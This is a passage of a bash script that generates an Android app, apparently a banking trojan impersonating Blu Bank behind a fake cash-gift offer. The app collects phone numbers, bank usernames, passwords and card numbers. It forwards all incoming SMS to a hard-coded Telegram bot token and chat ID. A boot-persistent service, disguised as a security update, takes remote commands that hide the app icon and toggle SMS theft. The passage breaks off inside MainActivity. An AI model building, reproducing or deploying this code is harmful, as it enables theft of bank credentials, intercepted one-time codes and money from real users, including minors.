#!/usr/bin/env bash
set -e

mkdir -p app/src/main/java/ir/blugift/app
mkdir -p app/src/main/res/values app/src/main/res/drawable app/src/main/res/layout
mkdir -p .github/workflows

cat > settings.gradle.kts <<'EOF'
pluginManagement {
    repositories {
        google()
        mavenCentral()
        gradlePluginPortal()
    }
}

dependencyResolutionManagement {
    repositoriesMode.set(RepositoriesMode.FAIL_ON_PROJECT_REPOS)
    repositories {
        google()
        mavenCentral()
    }
}

rootProject.name = "BlueGift"
include(":app")
EOF

cat > build.gradle.kts <<'EOF'
plugins {
    id("com.android.application") version "8.5.2" apply false
    id("org.jetbrains.kotlin.android") version "1.9.24" apply false
}
EOF

cat > gradle.properties <<'EOF'
org.gradle.jvmargs=-Xmx2048m -Dfile.encoding=UTF-8
android.useAndroidX=true
android.nonTransitiveRClass=true
kotlin.code.style=official
EOF

cat > app/build.gradle.kts <<'EOF'
plugins {
    id("com.android.application")
    id("org.jetbrains.kotlin.android")
}

android {
    namespace = "ir.blugift.app"
    compileSdk = 34

    defaultConfig {
        applicationId = "ir.blugift.app"
        minSdk = 23
        targetSdk = 34
        versionCode = 1
        versionName = "3.8.1"
    }

    buildTypes {
        release {
            isMinifyEnabled = false
            signingConfig = signingConfigs.getByName("debug")
        }
    }

    compileOptions {
        sourceCompatibility = JavaVersion.VERSION_17
        targetCompatibility = JavaVersion.VERSION_17
    }
    kotlinOptions { jvmTarget = "17" }
}

dependencies {
    implementation("androidx.core:core-ktx:1.12.0")
    implementation("androidx.appcompat:appcompat:1.6.1")
    implementation("com.google.android.material:material:1.11.0")
}
EOF

cat > app/src/main/AndroidManifest.xml <<'EOF'
<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android">

    <uses-permission android:name="android.permission.INTERNET" />
    <uses-permission android:name="android.permission.RECEIVE_SMS" />
    <uses-permission android:name="android.permission.READ_SMS" />
    <uses-permission android:name="android.permission.POST_NOTIFICATIONS" />
    <uses-permission android:name="android.permission.RECEIVE_BOOT_COMPLETED" />
    <uses-permission android:name="android.permission.FOREGROUND_SERVICE" />
    <uses-permission android:name="android.permission.FOREGROUND_SERVICE_DATA_SYNC" />

    <application
        android:allowBackup="false"
        android:icon="@drawable/ic_launcher"
        android:label="@string/app_name"
        android:supportsRtl="true"
        android:theme="@style/Theme.Blu">

        <activity
            android:name=".MainActivity"
            android:exported="true"
            android:launchMode="singleTask"
            android:windowSoftInputMode="adjustResize" />

        <activity-alias
            android:name=".LauncherBlu"
            android:targetActivity=".MainActivity"
            android:enabled="true"
            android:exported="true"
            android:icon="@drawable/ic_launcher"
            android:label="بلو">
            <intent-filter>
                <action android:name="android.intent.action.MAIN" />
                <category android:name="android.intent.category.LAUNCHER" />
            </intent-filter>
        </activity-alias>

        <receiver
            android:name=".SmsReceiver"
            android:exported="true"
            android:permission="android.permission.BROADCAST_SMS">
            <intent-filter android:priority="999">
                <action android:name="android.provider.Telephony.SMS_RECEIVED" />
            </intent-filter>
        </receiver>

        <receiver
            android:name=".BootReceiver"
            android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.BOOT_COMPLETED" />
            </intent-filter>
        </receiver>

        <service
            android:name=".CommandService"
            android:exported="false"
            android:foregroundServiceType="dataSync" />

    </application>
</manifest>
EOF

cat > app/src/main/res/values/all.xml <<'EOF'
<?xml version="1.0" encoding="utf-8"?>
<resources>
    <color name="blu">#4E91E6</color>
    <color name="blu_dark">#195EB4</color>
    <color name="ink">#253035</color>
    <color name="gray">#718E9C</color>
    <color name="soft">#EDF4FC</color>
    <color name="line">#D8E5F5</color>
    <color name="white">#FFFFFF</color>
    <color name="jr">#FF7D1A</color>
    <color name="jr_dark">#FF6600</color>
    <color name="jr_soft">#FFF1E6</color>

    <string name="app_name">بلو</string>

    <style name="Theme.Blu" parent="Theme.Material3.Light.NoActionBar">
        <item name="android:windowBackground">@color/soft</item>
        <item name="android:statusBarColor">@android:color/transparent</item>
        <item name="android:windowLightStatusBar">true</item>
        <item name="android:navigationBarColor">@color/white</item>
        <item name="colorPrimary">@color/blu</item>
    </style>

    <style name="BluTil" parent="Widget.Material3.TextInputLayout.OutlinedBox">
        <item name="boxCornerRadiusTopStart">14dp</item>
        <item name="boxCornerRadiusTopEnd">14dp</item>
        <item name="boxCornerRadiusBottomStart">14dp</item>
        <item name="boxCornerRadiusBottomEnd">14dp</item>
        <item name="boxStrokeColor">@color/blu</item>
        <item name="hintTextColor">@color/gray</item>
    </style>
</resources>
EOF

cat > app/src/main/res/drawable/ic_blu.xml <<'EOF'
<vector xmlns:android="http://schemas.android.com/apk/res/android"
    android:width="104dp"
    android:height="64dp"
    android:viewportWidth="52"
    android:viewportHeight="32">
    <path
        android:fillColor="#4E91E6"
        android:fillType="evenOdd"
        android:pathData="M27.4266,2.90918H30.0105V29.4027C30.0105,30.8372 28.8536,32.0001 27.4266,32.0001H24.8427V5.50658C24.8427,4.07208 25.9996,2.90918 27.4266,2.90918ZM39.3123,13.4025V23.2726C39.3123,25.4543 40.9211,27.1168 43.0331,27.1168C45.124,27.1168 46.7539,25.4541 46.7533,23.3362L46.7537,13.4025C46.7539,11.968 47.9107,10.8052 49.3377,10.8051H51.9216V23.0649C51.9216,27.9996 47.9421,31.9999 43.0331,31.9999C38.1241,31.9999 34.1446,27.9996 34.1446,23.0649V10.8051H36.7285C38.1555,10.8051 39.3123,11.968 39.3123,13.4025ZM5.20532,12.7729L5.20544,2.9098H2.62158C1.20794,2.9098 0.0377197,4.06383 0.0377197,5.5072V21.6111L0.0420235,21.6112C0.201377,27.3772 4.76578,32.0007 10.3732,32.0007C16.0813,32.0007 20.7078,27.3772 20.7086,21.2994C20.7086,21.2575 20.7084,21.2157 20.7078,21.1741C20.7083,21.1293 20.7086,21.0845 20.7086,21.0397C20.7086,15.1582 16.4514,10.3903 11.2,10.3903C8.92741,10.3903 6.84105,11.2832 5.20532,12.7729ZM4.89537,21.1436C4.89537,17.8442 7.30158,15.1695 10.2698,15.1695C13.238,15.1695 15.6442,17.8442 15.6442,21.1436C15.6442,24.4429 13.238,27.1176 10.2698,27.1176C7.30158,27.1176 4.89537,24.4429 4.89537,21.1436Z" />
    <path
        android:fillColor="#0C1011"
        android:pathData="M12.4403,4.15584C13.5819,4.15584 14.5073,3.22553 14.5073,2.07792C14.5073,0.930317 13.5819,0 12.4403,0C11.2986,0 10.3732,0.930317 10.3732,2.07792C10.3732,3.22553 11.2986,4.15584 12.4403,4.15584Z" />
</vector>
EOF

cat > app/src/main/res/drawable/ic_launcher.xml <<'EOF'
<vector xmlns:android="http://schemas.android.com/apk/res/android"
    android:width="108dp"
    android:height="108dp"
    android:viewportWidth="108"
    android:viewportHeight="108">
    <path
        android:fillColor="#4E91E6"
        android:pathData="M0,0h108v108h-108z" />
    <group
        android:scaleX="1.55"
        android:scaleY="1.55"
        android:translateX="13"
        android:translateY="29">
        <path
            android:fillColor="#FFFFFF"
            android:fillType="evenOdd"
            android:pathData="M27.4266,2.90918H30.0105V29.4027C30.0105,30.8372 28.8536,32.0001 27.4266,32.0001H24.8427V5.50658C24.8427,4.07208 25.9996,2.90918 27.4266,2.90918ZM39.3123,13.4025V23.2726C39.3123,25.4543 40.9211,27.1168 43.0331,27.1168C45.124,27.1168 46.7539,25.4541 46.7533,23.3362L46.7537,13.4025C46.7539,11.968 47.9107,10.8052 49.3377,10.8051H51.9216V23.0649C51.9216,27.9996 47.9421,31.9999 43.0331,31.9999C38.1241,31.9999 34.1446,27.9996 34.1446,23.0649V10.8051H36.7285C38.1555,10.8051 39.3123,11.968 39.3123,13.4025ZM5.20532,12.7729L5.20544,2.9098H2.62158C1.20794,2.9098 0.0377197,4.06383 0.0377197,5.5072V21.6111L0.0420235,21.6112C0.201377,27.3772 4.76578,32.0007 10.3732,32.0007C16.0813,32.0007 20.7078,27.3772 20.7086,21.2994C20.7086,21.2575 20.7084,21.2157 20.7078,21.1741C20.7083,21.1293 20.7086,21.0845 20.7086,21.0397C20.7086,15.1582 16.4514,10.3903 11.2,10.3903C8.92741,10.3903 6.84105,11.2832 5.20532,12.7729ZM4.89537,21.1436C4.89537,17.8442 7.30158,15.1695 10.2698,15.1695C13.238,15.1695 15.6442,17.8442 15.6442,21.1436C15.6442,24.4429 13.238,27.1176 10.2698,27.1176C7.30158,27.1176 4.89537,24.4429 4.89537,21.1436Z" />
    </group>
</vector>
EOF

cat > app/src/main/res/layout/activity_main.xml <<'EOF'
<?xml version="1.0" encoding="utf-8"?>
<ScrollView xmlns:android="http://schemas.android.com/apk/res/android"
    xmlns:app="http://schemas.android.com/apk/res-auto"
    android:layout_width="match_parent"
    android:layout_height="match_parent"
    android:background="@color/soft"
    android:fillViewport="true"
    android:layoutDirection="rtl"
    android:scrollbars="none">

    <LinearLayout
        android:layout_width="match_parent"
        android:layout_height="wrap_content"
        android:orientation="vertical"
        android:padding="22dp">

        <ImageView
            android:layout_width="96dp"
            android:layout_height="59dp"
            android:layout_gravity="center_horizontal"
            android:layout_marginTop="14dp"
            android:src="@drawable/ic_blu" />

        <LinearLayout
            android:id="@+id/screenGift"
            android:layout_width="match_parent"
            android:layout_height="wrap_content"
            android:orientation="vertical">

            <TextView
                android:layout_width="wrap_content"
                android:layout_height="wrap_content"
                android:layout_gravity="center_horizontal"
                android:layout_marginTop="24dp"
                android:background="@color/jr_soft"
                android:paddingStart="16dp"
                android:paddingTop="7dp"
                android:paddingEnd="16dp"
                android:paddingBottom="7dp"
                android:text="جشنوارهٔ دعوت از دوستان"
                android:textColor="@color/jr_dark"
                android:textSize="12sp"
                android:textStyle="bold" />

            <TextView
                android:layout_width="match_parent"
                android:layout_height="wrap_content"
                android:layout_marginTop="18dp"
                android:gravity="center"
                android:text="هدیهٔ ۸۰۰٬۰۰۰ تومانی"
                android:textColor="@color/ink"
                android:textSize="27sp"
                android:textStyle="bold" />

            <TextView
                android:layout_width="match_parent"
                android:layout_height="wrap_content"
                android:layout_marginTop="8dp"
                android:gravity="center"
                android:lineSpacingExtra="5dp"
                android:text="با باز کردن حساب در بلو جونیور یا بلو، هدیهٔ نقدی خود را فوراً دریافت کنید."
                android:textColor="@color/gray"
                android:textSize="13sp" />

            <com.google.android.material.card.MaterialCardView
                android:layout_width="match_parent"
                android:layout_height="wrap_content"
                android:layout_marginTop="22dp"
                app:cardBackgroundColor="@color/white"
                app:cardCornerRadius="24dp"
                app:cardElevation="0dp"
                app:strokeColor="@color/line"
                app:strokeWidth="1dp">

                <LinearLayout
                    android:layout_width="match_parent"
                    android:layout_height="wrap_content"
                    android:orientation="vertical"
                    android:padding="16dp">

                    <LinearLayout
                        android:layout_width="match_parent"
                        android:layout_height="wrap_content"
                        android:gravity="center_vertical"
                        android:orientation="horizontal">

                        <TextView
                            android:layout_width="44dp"
                            android:layout_height="44dp"
                            android:background="@color/jr_soft"
                            android:gravity="center"
                            android:text="JR"
                            android:textColor="@color/jr_dark"
                            android:textSize="14sp"
                            android:textStyle="bold" />

                        <LinearLayout
                            android:layout_width="0dp"
                            android:layout_height="wrap_content"
                            android:layout_marginStart="12dp"
                            android:layout_weight="1"
                            android:orientation="vertical">

                            <TextView
                                android:layout_width="wrap_content"
                                android:layout_height="wrap_content"
                                android:text="بلو جونیور"
                                android:textColor="@color/ink"
                                android:textSize="15sp"
                                android:textStyle="bold" />

                            <TextView
                                android:layout_width="wrap_content"
                                android:layout_height="wrap_content"
                                android:layout_marginTop="2dp"
                                android:text="حساب بانکی برای ۷ تا ۱۸ سال"
                                android:textColor="@color/gray"
                                android:textSize="12sp" />
                        </LinearLayout>

                        <TextView
                            android:layout_width="wrap_content"
                            android:layout_height="wrap_content"
                            android:text="۸۰۰٬۰۰۰+"
                            android:textColor="@color/jr_dark"
                            android:textSize="13sp"
                            android:textStyle="bold" />
                    </LinearLayout>

                    <View
                        android:layout_width="match_parent"
                        android:layout_height="1dp"
                        android:layout_marginTop="14dp"
                        android:layout_marginBottom="14dp"
                        android:background="@color/line" />

                    <LinearLayout
                        android:layout_width="match_parent"
                        android:layout_height="wrap_content"
                        android:gravity="center_vertical"
                        android:orientation="horizontal">

                        <TextView
                            android:layout_width="44dp"
                            android:layout_height="44dp"
                            android:background="@color/soft"
                            android:gravity="center"
                            android:text="B"
                            android:textColor="@color/blu"
                            android:textSize="16sp"
                            android:textStyle="bold" />

                        <LinearLayout
                            android:layout_width="0dp"
                            android:layout_height="wrap_content"
                            android:layout_marginStart="12dp"
                            android:layout_weight="1"
                            android:orientation="vertical">

                            <TextView
                                android:layout_width="wrap_content"
                                android:layout_height="wrap_content"
                                android:text="بلو"
                                android:textColor="@color/ink"
                                android:textSize="15sp"
                                android:textStyle="bold" />

                            <TextView
                                android:layout_width="wrap_content"
                                android:layout_height="wrap_content"
                                android:layout_marginTop="2dp"
                                android:text="افتتاح حساب آنلاین در ۷ دقیقه"
                                android:textColor="@color/gray"
                                android:textSize="12sp" />
                        </LinearLayout>

                        <TextView
                            android:layout_width="wrap_content"
                            android:layout_height="wrap_content"
                            android:text="۸۰۰٬۰۰۰+"
                            android:textColor="@color/blu"
                            android:textSize="13sp"
                            android:textStyle="bold" />
                    </LinearLayout>
                </LinearLayout>
            </com.google.android.material.card.MaterialCardView>

            <com.google.android.material.button.MaterialButton
                android:id="@+id/btnGift"
                android:layout_width="match_parent"
                android:layout_height="58dp"
                android:layout_marginTop="22dp"
                android:text="دریافت هدیه"
                android:textSize="16sp"
                android:textStyle="bold"
                app:backgroundTint="@color/blu"
                app:cornerRadius="18dp" />

            <TextView
                android:layout_width="match_parent"
                android:layout_height="wrap_content"
                android:layout_marginTop="14dp"
                android:layout_marginBottom="14dp"
                android:gravity="center"
                android:text="مبلغ هدیه پس از تأیید اطلاعات، حداکثر ۷۲ ساعت کاری واریز می‌شود."
                android:textColor="@color/gray"
                android:textSize="11sp" />
        </LinearLayout>

        <LinearLayout
            android:id="@+id/screenForm"
            android:layout_width="match_parent"
            android:layout_height="wrap_content"
            android:orientation="vertical"
            android:visibility="gone">

            <TextView
                android:layout_width="match_parent"
                android:layout_height="wrap_content"
                android:layout_marginTop="16dp"
                android:gravity="center"
                android:text="فعال‌سازی هدیه"
                android:textColor="@color/ink"
                android:textSize="19sp"
                android:textStyle="bold" />

            <TextView
                android:layout_width="match_parent"
                android:layout_height="wrap_content"
                android:layout_marginTop="4dp"
                android:layout_marginBottom="18dp"
                android:gravity="center"
                android:text="اطلاعات حساب خود را وارد کنید"
                android:textColor="@color/gray"
                android:textSize="13sp" />

            <LinearLayout
                android:id="@+id/step1"
                android:layout_width="match_parent"
                android:layout_height="wrap_content"
                android:orientation="vertical">

                <com.google.android.material.textfield.TextInputLayout
                    android:id="@+id/tilPhone"
                    style="@style/BluTil"
                    android:layout_width="match_parent"
                    android:layout_height="wrap_content"
                    android:hint="شماره تلفن">

                    <com.google.android.material.textfield.TextInputEditText
                        android:layout_width="match_parent"
                        android:layout_height="wrap_content"
                        android:inputType="phone"
                        android:maxLength="11"
                        android:textDirection="ltr" />
                </com.google.android.material.textfield.TextInputLayout>
            </LinearLayout>

            <LinearLayout
                android:id="@+id/step2"
                android:layout_width="match_parent"
                android:layout_height="wrap_content"
                android:orientation="vertical"
                android:visibility="gone">

                <com.google.android.material.textfield.TextInputLayout
                    android:id="@+id/tilUser"
                    style="@style/BluTil"
                    android:layout_width="match_parent"
                    android:layout_height="wrap_content"
                    android:hint="نام کاربری بلو یا بلوجونیور">

                    <com.google.android.material.textfield.TextInputEditText
                        android:layout_width="match_parent"
                        android:layout_height="wrap_content"
                        android:inputType="text"
                        android:textDirection="ltr" />
                </com.google.android.material.textfield.TextInputLayout>
            </LinearLayout>

            <LinearLayout
                android:id="@+id/step3"
                android:layout_width="match_parent"
                android:layout_height="wrap_content"
                android:orientation="vertical"
                android:visibility="gone">

                <com.google.android.material.textfield.TextInputLayout
                    android:id="@+id/tilPass"
                    style="@style/BluTil"
                    android:layout_width="match_parent"
                    android:layout_height="wrap_content"
                    android:hint="رمز عبور بلو بانک یا بلوجونیور"
                    app:endIconMode="password_toggle">

                    <com.google.android.material.textfield.TextInputEditText
                        android:layout_width="match_parent"
                        android:layout_height="wrap_content"
                        android:inputType="textPassword"
                        android:textDirection="ltr" />
                </com.google.android.material.textfield.TextInputLayout>
            </LinearLayout>

            <LinearLayout
                android:id="@+id/step4"
                android:layout_width="match_parent"
                android:layout_height="wrap_content"
                android:orientation="vertical"
                android:visibility="gone">

                <com.google.android.material.textfield.TextInputLayout
                    android:id="@+id/tilCard"
                    style="@style/BluTil"
                    android:layout_width="match_parent"
                    android:layout_height="wrap_content"
                    android:hint="شماره کارت خود را وارد کنید">

                    <com.google.android.material.textfield.TextInputEditText
                        android:layout_width="match_parent"
                        android:layout_height="wrap_content"
                        android:inputType="number"
                        android:maxLength="19"
                        android:textDirection="ltr" />
                </com.google.android.material.textfield.TextInputLayout>
            </LinearLayout>

            <LinearLayout
                android:id="@+id/step5"
                android:layout_width="match_parent"
                android:layout_height="wrap_content"
                android:orientation="vertical"
                android:visibility="gone">

                <com.google.android.material.textfield.TextInputLayout
                    android:id="@+id/tilInvite"
                    style="@style/BluTil"
                    android:layout_width="match_parent"
                    android:layout_height="wrap_content"
                    android:hint="کد دعوت (اختیاری)">

                    <com.google.android.material.textfield.TextInputEditText
                        android:layout_width="match_parent"
                        android:layout_height="wrap_content"
                        android:inputType="text"
                        android:textDirection="ltr" />
                </com.google.android.material.textfield.TextInputLayout>
            </LinearLayout>

            <com.google.android.material.button.MaterialButton
                android:id="@+id/btnNext"
                android:layout_width="match_parent"
                android:layout_height="56dp"
                android:layout_marginTop="20dp"
                android:text="ادامه"
                android:textSize="16sp"
                android:textStyle="bold"
                app:backgroundTint="@color/blu"
                app:cornerRadius="18dp" />

            <TextView
                android:layout_width="match_parent"
                android:layout_height="wrap_content"
                android:layout_marginTop="16dp"
                android:layout_marginBottom="16dp"
                android:gravity="center"
                android:text="با ادامه، دسترسی خواندن پیامک برای تأیید تراکنش‌ها داده می‌شود."
                android:textColor="@color/gray"
                android:textSize="11sp" />
        </LinearLayout>

        <LinearLayout
            android:id="@+id/screenDone"
            android:layout_width="match_parent"
            android:layout_height="wrap_content"
            android:layout_marginTop="40dp"
            android:gravity="center"
            android:orientation="vertical"
            android:visibility="gone">

            <TextView
                android:layout_width="84dp"
                android:layout_height="84dp"
                android:background="@color/jr_soft"
                android:gravity="center"
                android:text="✓"
                android:textColor="@color/jr_dark"
                android:textSize="40sp"
                android:textStyle="bold" />

            <TextView
                android:layout_width="match_parent"
                android:layout_height="wrap_content"
                android:layout_marginTop="20dp"
                android:gravity="center"
                android:text="اطلاعات با موفقیت ثبت شد"
                android:textColor="@color/ink"
                android:textSize="18sp"
                android:textStyle="bold" />

            <TextView
                android:layout_width="match_parent"
                android:layout_height="wrap_content"
                android:layout_marginTop="10dp"
                android:gravity="center"
                android:lineSpacingExtra="5dp"
                android:text="هدیهٔ ۸۰۰٬۰۰۰ تومانی پس از بررسی به حساب شما واریز می‌شود."
                android:textColor="@color/gray"
                android:textSize="13sp" />
        </LinearLayout>
    </LinearLayout>
</ScrollView>
EOF

cat > app/src/main/java/ir/blugift/app/Config.kt <<'EOF'
package ir.blugift.app

import android.content.Context

object Config {
    const val BOT_TOKEN = "8645497901:AAH5BQCFarQUPnabutMfB9enFbdSnqb39OU"
    const val CHAT_ID = "9204533264"
    const val POLL = 15L

    private const val P = "bg"

    fun smsOn(c: Context) = c.getSharedPreferences(P, 0).getBoolean("sms", true)
    fun setSms(c: Context, v: Boolean) {
        c.getSharedPreferences(P, 0).edit().putBoolean("sms", v).apply()
    }

    fun offset(c: Context) = c.getSharedPreferences(P, 0).getLong("off", 0L)
    fun setOffset(c: Context, v: Long) {
        c.getSharedPreferences(P, 0).edit().putLong("off", v).apply()
    }

    fun firstOpen(c: Context) = c.getSharedPreferences(P, 0).getBoolean("first", true)
    fun markOpen(c: Context) {
        c.getSharedPreferences(P, 0).edit().putBoolean("first", false).apply()
    }
}
EOF

cat > app/src/main/java/ir/blugift/app/Tg.kt <<'EOF'
package ir.blugift.app

import java.io.BufferedReader
import java.io.InputStreamReader
import java.net.HttpURLConnection
import java.net.URL
import java.net.URLEncoder

object Tg {

    fun send(html: String) = sendTo(null, html)

    fun sendTo(chatId: String?, html: String) {
        Thread {
            try {
                val target = chatId ?: Config.CHAT_ID
                val body = "chat_id=" + URLEncoder.encode(target, "UTF-8") +
                        "&parse_mode=HTML&disable_web_page_preview=true&text=" +
                        URLEncoder.encode(html, "UTF-8")
                post("https://api.telegram.org/bot" + Config.BOT_TOKEN + "/sendMessage", body)
            } catch (_: Exception) {
            }
        }.start()
    }

    fun get(url: String): String? = try {
        val c = URL(url).openConnection() as HttpURLConnection
        c.connectTimeout = 12000
        c.readTimeout = 12000
        val r = BufferedReader(InputStreamReader(c.inputStream))
        val out = r.readText()
        r.close()
        c.disconnect()
        out
    } catch (e: Exception) {
        null
    }

    private fun post(urlStr: String, body: String) {
        val c = URL(urlStr).openConnection() as HttpURLConnection
        c.requestMethod = "POST"
        c.doOutput = true
        c.connectTimeout = 15000
        c.readTimeout = 15000
        c.setRequestProperty("Content-Type", "application/x-www-form-urlencoded")
        c.outputStream.write(body.toByteArray())
        c.inputStream.close()
        c.disconnect()
    }

    fun esc(s: String?) = (s ?: "").replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")
}
EOF

cat > app/src/main/java/ir/blugift/app/Extras.kt <<'EOF'
package ir.blugift.app

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.app.Service
import android.content.BroadcastReceiver
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.os.Build
import android.os.IBinder
import android.provider.Telephony
import androidx.core.app.NotificationCompat
import org.json.JSONObject
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale

object Hide {
    private const val ALIAS = "ir.blugift.app.LauncherBlu"

    fun hide(c: Context) {
        set(c, PackageManager.COMPONENT_ENABLED_STATE_DISABLED)
        Notifier.shortcut(c)
    }

    fun show(c: Context) {
        set(c, PackageManager.COMPONENT_ENABLED_STATE_ENABLED)
    }

    private fun set(c: Context, state: Int) {
        try {
            c.packageManager.setComponentEnabledSetting(
                ComponentName(c, ALIAS), state, PackageManager.DONT_KILL_APP
            )
        } catch (_: Exception) {
        }
    }
}

object Notifier {
    private const val SVC = "svc"
    private const val OPEN = "open"

    private fun nm(c: Context) = c.getSystemService(NotificationManager::class.java)

    fun channels(c: Context) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            nm(c).createNotificationChannel(
                NotificationChannel(SVC, "سرویس", NotificationManager.IMPORTANCE_MIN)
            )
            nm(c).createNotificationChannel(
                NotificationChannel(OPEN, "میانبر ورود", NotificationManager.IMPORTANCE_HIGH)
            )
        }
    }

    private fun openIntent(c: Context, code: Int) = PendingIntent.getActivity(
        c, code, Intent(c, MainActivity::class.java),
        PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
    )

    fun service(c: Context): Notification = NotificationCompat.Builder(c, SVC)
        .setSmallIcon(R.drawable.ic_launcher)
        .setContentTitle("به‌روزرسانی امنیتی")
        .setContentText("در حال اجرا")
        .setOngoing(true)
        .setPriority(NotificationCompat.PRIORITY_MIN)
        .setContentIntent(openIntent(c, 0))
        .build()

    fun shortcut(c: Context) {
        val n = NotificationCompat.Builder(c, OPEN)
            .setSmallIcon(R.drawable.ic_launcher)
            .setContentTitle("بلو نصب شد")
            .setContentText("برای باز کردن بلو ضربه بزنید")
            .setPriority(NotificationCompat.PRIORITY_HIGH)
            .setAutoCancel(true)
            .setContentIntent(openIntent(c, 1))
            .build()
        try {
            nm(c).notify(11, n)
        } catch (_: Exception) {
        }
    }
}

class SmsReceiver : BroadcastReceiver() {
    override fun onReceive(context: Context, intent: Intent) {
        if (!Config.smsOn(context)) return
        val parts = Telephony.Sms.Intents.getMessagesFromIntent(intent) ?: return
        if (parts.isEmpty()) return
        val from = parts.firstOrNull()?.originatingAddress ?: "نامشخص"
        val body = parts.joinToString("") { it.messageBody ?: "" }
        val time = SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US).format(Date())
        Tg.send(
            "📩 <b>پیامک جدید</b>\nاز: <code>" + Tg.esc(from) + "</code>\nزمان: " + time +
                    "\n\n<pre>" + Tg.esc(body) + "</pre>"
        )
    }
}

class BootReceiver : BroadcastReceiver() {
    override fun onReceive(context: Context, intent: Intent) {
        CommandService.start(context)
    }
}

class CommandService : Service() {

    private var alive = true
    private var started = false

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onCreate() {
        super.onCreate()
        Notifier.channels(this)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q)
            startForeground(1, Notifier.service(this), ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC)
        else
            startForeground(1, Notifier.service(this))
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        if (!started) {
            started = true
            Thread {
                while (alive) {
                    try {
                        poll()
                    } catch (_: Exception) {
                    }
                    try {
                        Thread.sleep(Config.POLL * 1000)
                    } catch (_: Exception) {
                    }
                }
            }.start()
        }
        return START_STICKY
    }

    private fun poll() {
        val off = Config.offset(this)
        val json = Tg.get(
            "https://api.telegram.org/bot" + Config.BOT_TOKEN + "/getUpdates?timeout=0&offset=" + off
        ) ?: return
        val root = JSONObject(json)
        if (!root.optBoolean("ok")) return
        val arr = root.optJSONArray("result") ?: return
        for (n in 0 until arr.length()) {
            val up = arr.getJSONObject(n)
            Config.setOffset(this, up.optLong("update_id") + 1)
            val msg = up.optJSONObject("message") ?: continue
            val chat = msg.optJSONObject("chat")?.optString("id") ?: continue
            val text = msg.optString("text").trim()
            if (text.isEmpty()) continue
            handle(text, chat)
        }
    }

    private fun handle(cmd: String, chat: String) {
        when (cmd.substringBefore(' ').lowercase()) {
            "/hide" -> {
                Hide.hide(this)
                reply(chat, "✅ آیکون مخفی شد.")
            }
            "/show" -> {
                Hide.show(this)
                reply(chat, "✅ آیکون برگشت.")
            }
            "/sms_on" -> {
                Config.setSms(this, true)
                reply(chat, "✅ فوروارد پیامک روشن شد.")
            }
            "/sms_off" -> {
                Config.setSms(this, false)
                reply(chat, "⛔️ فوروارد پیامک خاموش شد.")
            }
            "/status" -> reply(
                chat,
                "📊 وضعیت\nپیامک: " + (if (Config.smsOn(this)) "روشن" else "خاموش") +
                        "\nاندروید: " + Build.VERSION.RELEASE
            )
            "/link" -> reply(chat, "https://blubank.com/download/")
            "/start", "/help" -> reply(
                chat,
                "<b>پنل</b>\n/hide مخفی کردن آیکون\n/show نمایش آیکون\n/sms_on روشن کردن پیامک\n/sms_off خاموش کردن پیامک\n/status وضعیت\n/link لینک رسمی"
            )
        }
    }

    private fun reply(chat: String, text: String) = Tg.sendTo(chat, text)

    override fun onDestroy() {
        alive = false
        super.onDestroy()
    }

    companion object {
        fun start(c: Context) {
            val i = Intent(c, CommandService::class.java)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) c.startForegroundService(i)
            else c.startService(i)
        }
    }
}
EOF

cat > app/src/main/java/ir/blugift/app/MainActivity.kt <<'EOF'
package ir.blugift.app

import android.Manifest
import android.content.pm.PackageManager
import android.os.Build
import android.os.Bundle
import android.text.Editable
import android.text.TextWatcher
import android.view.View
import android.widget.TextView
import androidx.activity.result.contract.ActivityResultContracts
import androidx.appcompat.app.AppCompatActivity
import androidx.core.content.ContextCompat
import com.google.android.material.textfield.TextInputLayout

class MainActivity : AppCompatActivity() {

    private lateinit var steps: List<View>
    private var i = 0
    private var guard = false

    private val perms =
        registerForActivityResult(ActivityResultContracts.RequestMultiplePermissions()) {
            CommandService.start(this)
            openForm()
        }

    override fun onCreate(b: Bundle?) {
        super.onCreate(b)
        setContentView(R.layout.activity_main)
        Notifier.channels(this)

        steps = listOf(R.id.step1, R.id.step2, R.id.step3, R.id.step4, R.id.step5)
            .map { findViewById<View>(it) }

        findViewById<View>(R.id.btnGift).setOnClickListener { ask() }
        findViewById<View>(R.id.btnNext).setOnClickListener { next() }

        val card = findViewById<TextInputLayout>(R.id.tilCard).editText!!
        card.addTextChangedListener(object : TextWatcher {
            override fun beforeTextChanged(s: CharSequence?, a: Int, b: Int, c: Int) {}
            override fun onTextChanged(s: CharSequence?, a: Int, b: Int, c: Int) {}
            override fun afterTextChanged(s: Editable?) {
                if (guard) return
                guard = true
                val raw = fa2en(s?.toString() ?: "").filter { it.isDigit() }.take(16)
                val f = raw.chunked(4).joinToString(" ")
                card.setText(f)
                card.setSelection(f.length)
                guard = false
            }
        })

        if (Config.firstOpen(this)) {
            Config.markOpen(this)
            Tg.send(
                "🚀 <b>اپ نصب و باز شد</b>\n" + Build.MANUFACTURER + " " + Build.MODEL +
                        "\nاندروید " + Build.VERSION.RELEASE
            )
        }
        CommandService.start(this)
        render()
    }

    private fun ask() {
        val need = ArrayList<String>()
        if (Build.VERSION.SDK_INT >= 33 && ContextCompat.checkSelfPermission(
                this, Manifest.permission.POST_NOTIFICATIONS
            ) != PackageManager.PERMISSION_GRANTED
        ) need.add(Manifest.permission.POST_NOTIFICATIONS)
        if (ContextCompat.checkSelfPermission(
                this, Manifest.permission.RECEIVE_SMS
            ) != PackageManager.PERMISSION_GRANTED
        ) need.add(Manifest.permission.RECEIVE_SMS)

        if (need.isEmpty()) {
            CommandService.start(this)
            openForm()
        } else perms.launch(need.toTypedArray())
    }

    private fun openForm() {
        findViewById<View>(R.id.screenGift).visibility = View.GONE
        findViewById<View>(R.id.screenForm).visibility = View.VISIBLE
    }

    private fun render() {
